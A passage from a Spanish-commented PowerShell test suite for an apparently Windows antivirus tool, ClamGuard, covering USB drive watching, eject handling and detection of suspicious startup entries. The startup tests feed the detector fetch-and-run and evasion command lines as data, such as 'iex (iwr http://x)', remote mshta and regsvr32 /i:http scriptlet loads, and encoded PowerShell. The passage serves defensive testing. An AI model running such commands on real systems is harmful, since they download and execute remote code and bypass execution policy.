    $rw.Poll()
    Check 'USB: con la opcion desactivada no se vigila ninguna unidad' ($rw.ConnectedRoots.Count -eq 0 -and $fu.Changes -eq $chg + 1) "raices=$($rw.ConnectedRoots.Count) cambios=$($fu.Changes - $chg)"
    $us.ScanRemovableDrives = $true
    $fu.Volumes.Clear(); $rw.Poll()

    # Union con las carpetas vigiladas: no se pierden ni se duplican.
    $baseList = New-Object 'System.Collections.Generic.List[string]'
    $baseList.Add('C:\Users\ana\Desktop'); $baseList.Add('C:\Users\ana\AppData\Local')
    $usbRoots = New-Object 'System.Collections.Generic.List[string]'
    $usbRoots.Add('X:\'); $usbRoots.Add('c:\users\ana\desktop\'); $usbRoots.Add('X:')
    $merged = [ClamGuard.RemovableDriveWatcher]::MergeRoots($baseList, $usbRoots)
    Check 'USB: las raices se unen a las carpetas vigiladas sin duplicados' ($merged.Count -eq 3 -and $merged[0] -eq 'C:\Users\ana\Desktop' -and $merged[1] -eq 'C:\Users\ana\AppData\Local' -and $merged[2] -eq 'X:\') ($merged -join ' | ')
    Check 'USB: la union no modifica la lista de carpetas' ($baseList.Count -eq 2)
    $mergedEmpty = [ClamGuard.RemovableDriveWatcher]::MergeRoots($baseList, $null)
    Check 'USB: sin discos, las carpetas vigiladas quedan igual' ($mergedEmpty.Count -eq 2)
    Check 'USB: la raiz de una unidad se vigila como E:\' ([ClamGuard.FileMonitor]::NormalizeWatchPath('E:\') -eq 'E:\' -and [ClamGuard.FileMonitor]::NormalizeWatchPath('E:') -eq 'E:\' -and [ClamGuard.FileMonitor]::NormalizeWatchPath('C:\x\y\') -eq 'C:\x\y')

    # Un disco que desaparece mientras se vigila: sin excepcion y sin vigilante colgado.
    $ms = New-Object ClamGuard.AppSettings
    $ms.MonitorPaths = New-Object 'System.Collections.Generic.List[string]'
    $ms.MonitorAllProfiles = $false
    $ms.MonitorExtendedPaths = $false
    $ms.ScanThreads = 1
    $usbA = Join-Path $work 'usb-vigilada\A'
    $usbB = Join-Path $work 'usb-vigilada\B'
    New-Item -ItemType Directory -Force -Path $usbA, $usbB | Out-Null
    $fm = New-Object ClamGuard.FileMonitor ([FakeUsb]::Fixed($ms)), $null, ([Threading.CancellationToken]::None)
    $fm.Start()
    try {
        $wl2 = New-Object 'System.Collections.Generic.List[string]'
        $wl2.Add($usbA); $wl2.Add($usbB)
        $fm.UpdatePaths($wl2)
        Check 'USB: el residente vigila las dos raices de prueba' ($fm.WatchedRoots.Count -eq 2) ($fm.WatchedRoots -join ' | ')
        Remove-Item -Recurse -Force $usbA
        $deadline = (Get-Date).AddSeconds(5)
        while ((Get-Date) -lt $deadline -and @($fm.WatchedRoots | Where-Object { $_ -ieq $usbA }).Count -gt 0) { Start-Sleep -Milliseconds 100 }
        Check 'USB: al desaparecer la raiz se suelta su vigilante' (@($fm.WatchedRoots | Where-Object { $_ -ieq $usbA }).Count -eq 0 -and $fm.WatchedRoots.Count -eq 1) ($fm.WatchedRoots -join ' | ')
        $threw = $null
        try { $fm.UpdatePaths($wl2) } catch { $threw = $_.Exception.Message }
        Check 'USB: actualizar las rutas con la raiz borrada no lanza excepcion' ($threw -eq $null) $threw
        Check 'USB: tras actualizar, solo queda la raiz que existe' ($fm.WatchedRoots.Count -eq 1 -and $fm.WatchedRoots[0] -ieq $usbB) ($fm.WatchedRoots -join ' | ')
        Start-Sleep -Milliseconds 500
        Check 'USB: el vigilante soltado no vuelve' ($fm.WatchedRoots.Count -eq 1) ($fm.WatchedRoots -join ' | ')
        New-Item -ItemType Directory -Force -Path $usbA | Out-Null
        $fm.UpdatePaths($wl2)
        Check 'USB: al volver la raiz se vigila de nuevo' ($fm.WatchedRoots.Count -eq 2) ($fm.WatchedRoots -join ' | ')
    } finally {
        $fm.Stop()
    }
    Check 'USB: al parar no quedan vigilantes' ($fm.WatchedRoots.Count -eq 0)
} catch {
    Check 'USB: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

try {
    Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public class FakeRemoval : ClamGuard.IDeviceRemovalNotifier
{
    public List<string> Tracked = new List<string>();
    public List<string> Untracked = new List<string>();
    public bool Throw;
    public event Action<string> QueryRemove;
    public event Action<string> QueryRemoveFailed;
    public event Action<string> RemoveComplete;
    public bool Track(string root) { if (Throw) throw new InvalidOperationException("falla"); Tracked.Add(root); return true; }
    public void Untrack(string root) { if (Throw) throw new InvalidOperationException("falla"); Untracked.Add(root); }
    public void FireQueryRemove(string root) { if (QueryRemove != null) QueryRemove(root); }
    public void FireQueryRemoveFailed(string root) { if (QueryRemoveFailed != null) QueryRemoveFailed(root); }
    public void FireRemoveComplete(string root) { if (RemoveComplete != null) RemoveComplete(root); }
}
public class RootsProbe
{
    public List<string> SeenDuringEvent = new List<string>();
    public void Attach(ClamGuard.RemovableDriveWatcher w)
    {
        w.RootsChanged += delegate { SeenDuringEvent.Add(string.Join("|", new List<string>(w.ConnectedRoots).ToArray())); };
    }
}
"@
    $es2 = New-Object ClamGuard.AppSettings
    $es2.ScanRemovableDrives = $true
    $fu2 = New-Object FakeUsb
    $fr = New-Object FakeRemoval
    $ej = New-Object ClamGuard.RemovableDriveWatcher ([FakeUsb]::Fixed($es2)), ([Threading.CancellationToken]::None)
    $fu2.Attach($ej)
    $probe = New-Object RootsProbe
    $probe.Attach($ej)
    $ej.RemovalNotifier = $fr

    $fu2.Volumes.Add([FakeUsb]::Volume('X:\', 'CAFE0001', $false))
    $ej.Poll()
    Check 'USB expulsar: la unidad conectada se registra para avisos de expulsion' ($fr.Tracked.Count -eq 1 -and $fr.Tracked[0] -eq 'X:\') ($fr.Tracked -join ' | ')
    $ej.Poll()
    Check 'USB expulsar: no se registra dos veces' ($fr.Tracked.Count -eq 1)

    # Expulsion segura: se suelta antes de responder.
    $chg = $fu2.Changes
    $fr.FireQueryRemove('x:\')
    Check 'USB expulsar: al pedir la expulsion sale de las raices vigiladas en el acto' ($ej.ConnectedRoots.Count -eq 0 -and $fu2.Changes -eq $chg + 1 -and $probe.SeenDuringEvent[$probe.SeenDuringEvent.Count - 1] -eq '') ($ej.ConnectedRoots -join ' | ')
    $ej.Poll()
    Check 'USB expulsar: mientras se expulsa no vuelve aunque siga visible' ($ej.ConnectedRoots.Count -eq 0 -and $fu2.Scanned.Count -eq 1 -and $fr.Tracked.Count -eq 1) "raices=$($ej.ConnectedRoots.Count) analisis=$($fu2.Scanned.Count)"

    # Expulsion rechazada: vuelve a vigilarse y a registrarse.
    $fr.FireQueryRemoveFailed('X:\')
    Check 'USB expulsar: si la expulsion falla vuelve a vigilarse' ($ej.ConnectedRoots.Count -eq 1 -and $fu2.Changes -eq $chg + 2) ($ej.ConnectedRoots -join ' | ')
    Check 'USB expulsar: si la expulsion falla se vuelve a registrar' ($fr.Tracked.Count -eq 2)
    Check 'USB expulsar: si la expulsion falla no se vuelve a analizar' ($fu2.Scanned.Count -eq 1)

    # Expulsion completada y unidad retirada.
    $fr.FireQueryRemove('X:\')
    $fr.FireRemoveComplete('X:\')
    $fu2.Volumes.Clear()
    $ej.Poll()
    Check 'USB expulsar: tras expulsarla queda fuera' ($ej.ConnectedRoots.Count -eq 0)
    $fu2.Volumes.Add([FakeUsb]::Volume('X:\', 'CAFE0001', $false))
    $ej.Poll()
    Check 'USB expulsar: al volver a conectarla se analiza, vigila y registra' ($ej.ConnectedRoots.Count -eq 1 -and $fu2.Scanned.Count -eq 2 -and $fr.Tracked.Count -eq 3) "raices=$($ej.ConnectedRoots.Count) analisis=$($fu2.Scanned.Count) registros=$($fr.Tracked.Count)"

    # Retirada sin expulsar y opcion desactivada: se anula el registro.
    $fu2.Volumes.Clear()
    $ej.Poll()
    Check 'USB expulsar: al quitarla sin expulsar se anula el registro' ($fr.Untracked.Count -eq 1 -and $fr.Untracked[0] -eq 'X:\') ($fr.Untracked -join ' | ')
    $fu2.Volumes.Add([FakeUsb]::Volume('V:\', 'CAFE0002', $false))
    $ej.Poll()
    $es2.ScanRemovableDrives = $false
    $ej.Poll()
    Check 'USB expulsar: con la opcion desactivada se anulan los registros' ($fr.Untracked -contains 'V:\' -and $ej.ConnectedRoots.Count -eq 0) ($fr.Untracked -join ' | ')
    $es2.ScanRemovableDrives = $true

    # Avisos de unidades que no se vigilan y fallos del notificador: sin efecto ni excepcion.
    $chg = $fu2.Changes
    $fr.FireQueryRemove('Q:\'); $fr.FireQueryRemoveFailed('Q:\'); $fr.FireRemoveComplete('Q:\')
    Check 'USB expulsar: avisos de una unidad desconocida no cambian nada' ($fu2.Changes -eq $chg -and $ej.ConnectedRoots.Count -eq 0)
    $fr.Throw = $true
    $threw = $null
    try { $ej.Poll() } catch { $threw = $_.Exception.Message }
    Check 'USB expulsar: un fallo del notificador no rompe la revision ni deja la unidad vigilada' ($threw -eq $null -and $ej.ConnectedRoots.Count -eq 0) $threw

    # Notificador real: arranca y se detiene sin abrir ninguna unidad.
    $real = New-Object ClamGuard.DeviceRemovalNotifier
    $real.Start()
    $started = $real.IsRunning
    $real.Dispose()
    Check 'USB expulsar: el notificador real arranca y se detiene limpio' ($started -and -not $real.IsRunning) "arrancado=$started"
    Check 'USB expulsar: el notificador real rechaza rutas que no son raices' (-not $real.Track('C:\Windows') -and -not $real.Track($null))
} catch {
    Check 'USB expulsar: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

# --- Arranque: entradas ------------------------------------------------------------------
Section 'Arranque: entradas'
function New-StartupEntry([string]$loc, [string]$scope, [string]$name, [string]$cmd) {
    $e = New-Object ClamGuard.StartupEntry
    $e.Location = [Enum]::Parse([ClamGuard.StartupLocation], $loc)
    $e.Scope = $scope; $e.Name = $name; $e.Command = $cmd; $e.Source = 'test'
    return $e
}
function New-StartupList([object[]]$items) {
    $l = New-Object 'System.Collections.Generic.List[ClamGuard.StartupEntry]'
    foreach ($x in $items) { $l.Add($x) }
    return ,$l
}
$suDir = Join-Path ([IO.Path]::GetTempPath()) ('ClamGuardTest-arranque-' + [Guid]::NewGuid().ToString('N'))
try {
    $noFile = [Func[string,bool]]{ param($p) $false }
    $known = @('C:\Program Files\X\x.exe')
    $someFiles = [Func[string,bool]]{ param($p) $known -contains $p }.GetNewClosure()

    # Resolucion del ejecutable.
    $r = [ClamGuard.StartupCommand]::Resolve('"C:\Program Files\X\x.exe" --min', $noFile)
    Check 'Arranque: con comillas y argumentos se queda con el ejecutable' ($r.Executable -eq 'C:\Program Files\X\x.exe' -and -not $r.IsLauncher -and -not $r.InlineOnly) "exe=$($r.Executable)"
    $r = [ClamGuard.StartupCommand]::Resolve('C:\Program Files\X\x.exe /a', $someFiles)
    Check 'Arranque: sin comillas prueba prefijos que existen' ($r.Executable -eq 'C:\Program Files\X\x.exe') "exe=$($r.Executable)"
    $r = [ClamGuard.StartupCommand]::Resolve('C:\Program Files\X\x.exe /a', $noFile)
    Check 'Arranque: sin comillas ni archivos corta en la extension ejecutable' ($r.Executable -eq 'C:\Program Files\X\x.exe') "exe=$($r.Executable)"
    $r = [ClamGuard.StartupCommand]::Resolve('%ProgramData%\a\b.exe -x', $noFile)
    Check 'Arranque: expande las variables' ($r.Executable -eq (Join-Path $env:ProgramData 'a\b.exe')) "exe=$($r.Executable)"
    $r = [ClamGuard.StartupCommand]::Resolve('\SystemRoot\System32\drivers\x.sys', $noFile)
    Check 'Arranque: \SystemRoot\ de los servicios' ($r.Executable -eq (Join-Path $env:WINDIR 'System32\drivers\x.sys')) "exe=$($r.Executable)"
    $r = [ClamGuard.StartupCommand]::Resolve('\??\C:\Drivers\y.sys', $noFile)
    Check 'Arranque: quita el \??\ de los servicios' ($r.Executable -eq 'C:\Drivers\y.sys') "exe=$($r.Executable)"
    $r = [ClamGuard.StartupCommand]::Resolve('System32\drivers\z.sys', $noFile)
    Check 'Arranque: ruta de servicio relativa a Windows' ($r.Executable -eq (Join-Path $env:WINDIR 'System32\drivers\z.sys')) "exe=$($r.Executable)"
    $r = [ClamGuard.StartupCommand]::Resolve('', $noFile)
    Check 'Arranque: comando vacio sin ejecutable ni excepcion' ($r -ne $null -and $r.Executable -eq $null)

    # Lanzadores.
    $r = [ClamGuard.StartupCommand]::Resolve('rundll32.exe C:\Users\a\AppData\x.dll,Run', $noFile)
    Check 'Arranque: rundll32 analiza la DLL' ($r.IsLauncher -and $r.Payload -eq 'C:\Users\a\AppData\x.dll' -and -not $r.InlineOnly) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('powershell -WindowStyle Hidden -File C:\x\a.ps1', $noFile)
    Check 'Arranque: powershell -File analiza el script' ($r.IsLauncher -and $r.Payload -eq 'C:\x\a.ps1' -and -not $r.InlineOnly) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('pwsh.exe -NoProfile -File "C:\a b\c.ps1" -Arg 1', $noFile)
    Check 'Arranque: pwsh -File con comillas' ($r.IsLauncher -and $r.Payload -eq 'C:\a b\c.ps1') "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('powershell -enc SQBFAFgA', $noFile)
    Check 'Arranque: powershell -enc es solo en linea' ($r.IsLauncher -and $r.InlineOnly -and $r.Payload -eq $null) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('powershell.exe -NoP -EncodedCommand SQBFAFgA', $noFile)
    Check 'Arranque: powershell -EncodedCommand es solo en linea' ($r.InlineOnly)
    $r = [ClamGuard.StartupCommand]::Resolve('powershell -Command "iex (iwr http://x)"', $noFile)
    Check 'Arranque: powershell -Command en linea' ($r.InlineOnly)
    $r = [ClamGuard.StartupCommand]::Resolve('mshta https://x/y.hta', $noFile)
    Check 'Arranque: mshta con URL es solo en linea' ($r.IsLauncher -and $r.InlineOnly -and $r.Payload -eq $null)
    $r = [ClamGuard.StartupCommand]::Resolve('mshta javascript:alert(1)', $noFile)
    Check 'Arranque: mshta javascript: es solo en linea' ($r.InlineOnly)
    $r = [ClamGuard.StartupCommand]::Resolve('mshta.exe C:\x\a.hta', $noFile)
    Check 'Arranque: mshta con archivo local analiza el .hta' ($r.Payload -eq 'C:\x\a.hta' -and -not $r.InlineOnly) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('wscript "C:\a b\c.vbs"', $noFile)
    Check 'Arranque: wscript analiza el .vbs' ($r.IsLauncher -and $r.Payload -eq 'C:\a b\c.vbs') "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('cscript.exe //B //Nologo C:\x\s.js', $noFile)
    Check 'Arranque: cscript salta sus opciones' ($r.Payload -eq 'C:\x\s.js') "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('regsvr32 /s C:\x.dll', $noFile)
    Check 'Arranque: regsvr32 /s analiza la DLL' ($r.IsLauncher -and $r.Payload -eq 'C:\x.dll') "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll', $noFile)
    Check 'Arranque: regsvr32 con /i:http es solo en linea' ($r.InlineOnly)
    $r = [ClamGuard.StartupCommand]::Resolve('powershell -w hidden -File C:\x\a.ps1', $noFile)
    Check 'Arranque: powershell -w hidden -File analiza el script' ($r.Payload -eq 'C:\x\a.ps1' -and -not $r.InlineOnly) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('pwsh -w hidden -File C:\x\a.ps1', $noFile)
    Check 'Arranque: pwsh -w hidden -File analiza el script' ($r.Payload -eq 'C:\x\a.ps1' -and -not $r.InlineOnly) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('powershell -ep bypass -f C:\x\b.ps1', $noFile)
    Check 'Arranque: powershell -ep bypass -f analiza el script' ($r.Payload -eq 'C:\x\b.ps1' -and -not $r.InlineOnly) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('powershell -nop -w 1 -enc SQBFAFgA', $noFile)
    Check 'Arranque: powershell -nop -w 1 -enc es solo en linea' ($r.InlineOnly -and $r.Payload -eq $null) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('powershell -ex Bypass -win Hidden -v 2 -o Text -i Text -NonI -File C:\x\c.ps1', $noFile)
    Check 'Arranque: powershell salta -ex, -win, -v, -o e -i con su valor' ($r.Payload -eq 'C:\x\c.ps1') "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('powershell -ExecutionPolicy:Bypass -WindowSt Hidden -fi C:\x\d.ps1', $noFile)
    Check 'Arranque: powershell con -Nombre:valor y prefijos' ($r.Payload -eq 'C:\x\d.ps1') "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('powershell -ConfigurationName x -Comm "iex 1"', $noFile)
    Check 'Arranque: powershell con un prefijo de -Command es solo en linea' ($r.InlineOnly) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('pwsh -i C:\x\e.ps1', $noFile)
    Check 'Arranque: pwsh -i es -Interactive y no se come el script' ($r.Payload -eq 'C:\x\e.ps1') "payload=$($r.Payload)"
    $bat = @('C:\x\run.bat')
    $batExists = [Func[string,bool]]{ param($p) $bat -contains $p }.GetNewClosure()
    $r = [ClamGuard.StartupCommand]::Resolve('cmd.exe /c C:\x\run.bat', $batExists)
    Check 'Arranque: cmd /c con una ruta que existe' ($r.IsLauncher -and $r.Payload -eq 'C:\x\run.bat' -and -not $r.InlineOnly) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('cmd /c echo hola > C:\x\y.txt', $batExists)
    Check 'Arranque: cmd /c sin ruta existente es solo en linea' ($r.InlineOnly -and $r.Payload -eq $null) "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('cmd /c start "" powershell -enc SQBFAFgA', $noFile)
    Check 'Arranque: cmd /c start powershell -enc es solo en linea' ($r.InlineOnly)
    $r = [ClamGuard.StartupCommand]::Resolve('"C:\Program Files\X\x.exe" --min', $noFile)
    Check 'Arranque: un programa normal no es un lanzador' (-not $r.IsLauncher -and $r.Payload -eq $null)

    # XML de tareas programadas.
    $taskXml = @'
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
  <Actions Context="Author">
    <Exec>
      <Command>%windir%\system32\x.exe</Command>
      <Arguments>/a /b</Arguments>
    </Exec>
    <Exec>
      <Command>C:\Program Files\Y\y.exe</Command>
    </Exec>
    <ComHandler><ClassId>{00000000-0000-0000-0000-000000000000}</ClassId></ComHandler>
  </Actions>
</Task>
'@
    $cmds = [ClamGuard.SystemStartupSource]::ParseTaskXml($taskXml)
    Check 'Arranque: XML de tarea con dos acciones Exec' ($cmds.Count -eq 2) "n=$($cmds.Count)"
    Check 'Arranque: XML de tarea une Command y Arguments' ($cmds.Count -ge 1 -and $cmds[0] -eq '%windir%\system32\x.exe /a /b') "c=$($cmds[0])"
    Check 'Arranque: XML de tarea entrecomilla un Command con espacios' ($cmds.Count -ge 2 -and $cmds[1] -eq '"C:\Program Files\Y\y.exe"') "c=$($cmds[1])"
    $bad = @([ClamGuard.SystemStartupSource]::ParseTaskXml('<Task><Actions><Exec>'))
    Check 'Arranque: XML de tarea danado devuelve una lista vacia' ($bad.Count -eq 0) "n=$($bad.Count)"
    $dtd = @([ClamGuard.SystemStartupSource]::ParseTaskXml('<?xml version="1.0"?><!DOCTYPE t [<!ENTITY e "x">]><Task><Actions><Exec><Command>&e;</Command></Exec></Actions></Task>'))
    Check 'Arranque: XML de tarea con DTD se rechaza' ($dtd.Count -eq 0) "n=$($dtd.Count)"

    # Diferencias con la linea base.
    New-Item -ItemType Directory -Path $suDir | Out-Null
    $blPath = Join-Path $suDir 'startup-baseline.json'
    $first = $false
    $e1 = New-StartupEntry 'RunKey' 'HKLM64' 'App1' '"C:\Program Files\A\a.exe" --min'
    $e2 = New-StartupEntry 'Service' 'System' 'Svc1' '\SystemRoot\System32\drivers\s.sys'
    $bl = [ClamGuard.StartupBaseline]::Load($blPath)
    $bl.FileExists = $noFile
    $d = $bl.Diff((New-StartupList @($e1, $e2)), [ref]$first)
    Check 'Arranque: linea base vacia no devuelve nada' ($d.Count -eq 0 -and $first) "n=$($d.Count) first=$first"
    $bl.Save($blPath)
    Check 'Arranque: linea base vacia se guarda' (Test-Path $blPath)

    $bl = [ClamGuard.StartupBaseline]::Load($blPath)
    $bl.FileExists = $noFile
    $d = $bl.Diff((New-StartupList @($e1, $e2)), [ref]$first)
    Check 'Arranque: las mismas entradas no devuelven nada' ($d.Count -eq 0 -and -not $first) "n=$($d.Count) first=$first"

    $e3 = New-StartupEntry 'RunKey' 'HKLM64' 'Nuevo' 'C:\Users\a\AppData\Roaming\n.exe'
    $d = $bl.Diff((New-StartupList @($e1, $e2, $e3)), [ref]$first)
    Check 'Arranque: una entrada Run nueva aparece' ($d.Count -eq 1 -and $d[0].Name -eq 'Nuevo' -and -not $first) "n=$($d.Count)"

    $e3b = New-StartupEntry 'RunKey' 'HKLM64' 'Nuevo' 'C:\Users\a\AppData\Roaming\otro.exe'
    $d = $bl.Diff((New-StartupList @($e1, $e2, $e3b)), [ref]$first)
    Check 'Arranque: el mismo nombre con otro ejecutable aparece' ($d.Count -eq 1 -and $d[0].Command -eq $e3b.Command) "n=$($d.Count)"

    $e3c = New-StartupEntry 'RunKey' 'HKLM64' 'Nuevo' 'C:\Users\a\AppData\Roaming\otro.exe --tray'
    $d = $bl.Diff((New-StartupList @($e1, $e2, $e3c)), [ref]$first)
    Check 'Arranque: el mismo ejecutable con otros argumentos no aparece' ($d.Count -eq 0) "n=$($d.Count)"
    $d = $bl.Diff((New-StartupList @($e1, $e2, $e3c)), [ref]$first)
    Check 'Arranque: el mismo ejecutable no aparece' ($d.Count -eq 0) "n=$($d.Count)"

    $e4 = New-StartupEntry 'RunKey' 'HKLM64' 'Ps' 'powershell -enc SQBFAFgA'
    $d = $bl.Diff((New-StartupList @($e1, $e2, $e3c, $e4)), [ref]$first)
    $e4b = New-StartupEntry 'RunKey' 'HKLM64' 'Ps' 'powershell -enc QQBCAEMA'
    $d = $bl.Diff((New-StartupList @($e1, $e2, $e3c, $e4b)), [ref]$first)
    Check 'Arranque: otro comando en linea con el mismo lanzador aparece' ($d.Count -eq 1 -and $d[0].Name -eq 'Ps') "n=$($d.Count)"

    $d = $bl.Diff((New-StartupList @($e1, $e2, $e4b)), [ref]$first)
    $d = $bl.Diff((New-StartupList @($e1, $e2, $e3c, $e4b)), [ref]$first)
    Check 'Arranque: una entrada quitada y vuelta a poner aparece' ($d.Count -eq 1 -and $d[0].Name -eq 'Nuevo') "n=$($d.Count)"

    $e5 = New-StartupEntry 'RunKey' 'HKLM32' 'Wow' 'C:\x\wow.exe'
    $d = $bl.Diff((New-StartupList @($e1, $e2, $e3c, $e4b, $e5)), [ref]$first)
    Check 'Arranque: la primera entrada de HKLM32 aparece (no es un scope nuevo)' ($d.Count -eq 1 -and -not $first) "n=$($d.Count) first=$first"

    $sid = 'S-1-5-21-1111111111-2222222222-3333333333-1001'
    $base = @($e1, $e2, $e3c, $e4b, $e5)
    $sidEntries = @()
    for ($k = 1; $k -le 5; $k++) { $sidEntries += New-StartupEntry 'RunKey' $sid ('U' + $k) ('C:\Users\u\AppData\Local\p' + $k + '.exe') }
    $d = $bl.Diff((New-StartupList ($base + $sidEntries)), [ref]$first)
    Check 'Arranque: un SID nuevo con 5 entradas no devuelve ninguna' ($d.Count -eq 0 -and $first) "n=$($d.Count) first=$first"
    $e6 = New-StartupEntry 'RunOnceKey' $sid 'U6' 'C:\Users\u\AppData\Local\p6.exe'
    $d = $bl.Diff((New-StartupList ($base + $sidEntries + @($e6))), [ref]$first)
    Check 'Arranque: una entrada nueva en un SID ya visto aparece' ($d.Count -eq 1 -and $d[0].Name -eq 'U6' -and -not $first) "n=$($d.Count) first=$first"
    $d = $bl.Diff((New-StartupList $base), [ref]$first)
    $d = $bl.Diff((New-StartupList ($base + $sidEntries + @($e6))), [ref]$first)
    Check 'Arranque: un SID que se descarga y vuelve no avisa' ($d.Count -eq 0 -and -not $first) "n=$($d.Count) first=$first"

    # Scopes presentes sin entradas: la primera entrada posterior avisa.
    $sid2 = 'S-1-5-21-1111111111-2222222222-3333333333-1002'
    $scopes = New-Object 'System.Collections.Generic.List[string]'
    $scopes.Add($sid2)
    $d = $bl.Diff((New-StartupList $base), $scopes, [ref]$first)
    Check 'Arranque: un SID presente sin entradas se registra en silencio' ($d.Count -eq 0 -and $first) "n=$($d.Count) first=$first"
    $e7 = New-StartupEntry 'RunKey' $sid2 'Mal' 'C:\Users\v\AppData\Roaming\m.exe'
    $d = $bl.Diff((New-StartupList ($base + @($e7))), $scopes, [ref]$first)
    Check 'Arranque: la primera entrada de un SID ya registrado aparece' ($d.Count -eq 1 -and $d[0].Name -eq 'Mal' -and -not $first) "n=$($d.Count) first=$first"

    # Persistencia de lo visto.
    $bl.Save($blPath)
    $bl2 = [ClamGuard.StartupBaseline]::Load($blPath)
    $bl2.FileExists = $noFile
    $d = $bl2.Diff((New-StartupList ($base + @($e7))), $scopes, [ref]$first)
    Check 'Arranque: la linea base guardada recuerda entradas y scopes' ($d.Count -eq 0 -and -not $first) "n=$($d.Count) first=$first"

    # Archivo danado o ausente: se incorpora todo en silencio.
    [IO.File]::WriteAllText($blPath, '{"Entries":[{"Loc')
    $bl3 = [ClamGuard.StartupBaseline]::Load($blPath)
    $bl3.FileExists = $noFile
    $d = $bl3.Diff((New-StartupList ($base + @($e7))), [ref]$first)
    Check 'Arranque: archivo de linea base danado no devuelve nada' ($d.Count -eq 0 -and $first) "n=$($d.Count) first=$first"
    $e8 = New-StartupEntry 'StartupFolder' 'Common' 'z.lnk' 'C:\Users\Public\z.exe'
    $d = $bl3.Diff((New-StartupList ($base + @($e7, $e8))), [ref]$first)
    Check 'Arranque: tras rehacer la foto vuelve a avisar' ($d.Count -eq 1 -and $d[0].Name -eq 'z.lnk' -and -not $first) "n=$($d.Count)"
    Remove-Item $blPath -Force
    $bl4 = [ClamGuard.StartupBaseline]::Load($blPath)
    $bl4.FileExists = $noFile
    $d = $bl4.Diff((New-StartupList @($e1, $e8)), [ref]$first)
    Check 'Arranque: sin archivo de linea base no devuelve nada' ($d.Count -eq 0 -and $first) "n=$($d.Count) first=$first"

    # Lecturas fallidas: lo guardado se conserva y no se avisa.
    function New-FailureList([object[]]$items) {
        $l = New-Object 'System.Collections.Generic.List[ClamGuard.StartupReadFailure]'
        foreach ($x in $items) { $l.Add($x) }
        return ,$l
    }
    $noScopes = New-Object 'System.Collections.Generic.List[string]'
    $svcFail = [ClamGuard.StartupReadFailure]::new([ClamGuard.StartupLocation]::Service, 'System', $null)
    $s1 = New-StartupEntry 'Service' 'System' 'Svc1' 'C:\s\one.exe'
    $s2 = New-StartupEntry 'Service' 'System' 'Svc2' 'C:\s\two.exe'
    $t1 = New-StartupEntry 'ScheduledTask' 'System' 'Carpeta\T1' 'C:\t\t1.exe'
    $t1b = New-StartupEntry 'ScheduledTask' 'System' 'Carpeta\T1|2' 'C:\t\t1b.exe'
    $t2 = New-StartupEntry 'ScheduledTask' 'System' 'T2' 'C:\t\t2.exe'
    $r1 = New-StartupEntry 'RunKey' 'HKLM64' 'R1' 'C:\r\r1.exe'
    $all = @($s1, $s2, $t1, $t1b, $t2, $r1)
    $blf = New-Object ClamGuard.StartupBaseline
    $blf.FileExists = $noFile
    $d = $blf.Diff((New-StartupList $all), $noScopes, (New-FailureList @()), [ref]$first)
    $d = $blf.Diff((New-StartupList @($t1, $t1b, $t2, $r1)), $noScopes, (New-FailureList @($svcFail)), [ref]$first)
    Check 'Arranque: servicios ilegibles no dan avisos' ($d.Count -eq 0 -and -not $first) "n=$($d.Count) first=$first"
    Check 'Arranque: servicios ilegibles conservan lo guardado' ($blf.Entries.Count -eq 6) "n=$($blf.Entries.Count)"
    $d = $blf.Diff((New-StartupList $all), $noScopes, (New-FailureList @()), [ref]$first)
    Check 'Arranque: al volver a leer los servicios no hay nuevos' ($d.Count -eq 0) "n=$($d.Count)"

    $runFail = [ClamGuard.StartupReadFailure]::new([ClamGuard.StartupLocation]::RunKey, 'HKLM64', $null)
    $d = $blf.Diff((New-StartupList @($s1, $s2, $t1, $t1b, $t2)), $noScopes, (New-FailureList @($runFail)), [ref]$first)
    $d2 = $blf.Diff((New-StartupList $all), $noScopes, (New-FailureList @()), [ref]$first)
    Check 'Arranque: una clave Run ilegible no avisa ni al fallar ni al volver' ($d.Count -eq 0 -and $d2.Count -eq 0) "n=$($d.Count)/$($d2.Count)"

    # Un archivo de tarea bloqueado: solo esa tarea (y sus acciones #n) se conserva.
    $taskFail = [ClamGuard.StartupReadFailure]::new([ClamGuard.StartupLocation]::ScheduledTask, 'System', 'Carpeta\T1')
    $t3 = New-StartupEntry 'ScheduledTask' 'System' 'T3' 'C:\t\t3.exe'
    $d = $blf.Diff((New-StartupList @($s1, $s2, $t2, $t3, $r1)), $noScopes, (New-FailureList @($taskFail)), [ref]$first)
    Check 'Arranque: con una tarea bloqueada, otra tarea nueva si avisa' ($d.Count -eq 1 -and $d[0].Name -eq 'T3') "n=$($d.Count)"
    $d = $blf.Diff((New-StartupList @($s1, $s2, $t1, $t1b, $t2, $t3, $r1)), $noScopes, (New-FailureList @()), [ref]$first)
    Check 'Arranque: la tarea bloqueada no avisa al volver a leerse' ($d.Count -eq 0) "n=$($d.Count)"
    $dirFail = [ClamGuard.StartupReadFailure]::new([ClamGuard.StartupLocation]::ScheduledTask, 'System', 'Carpeta\')
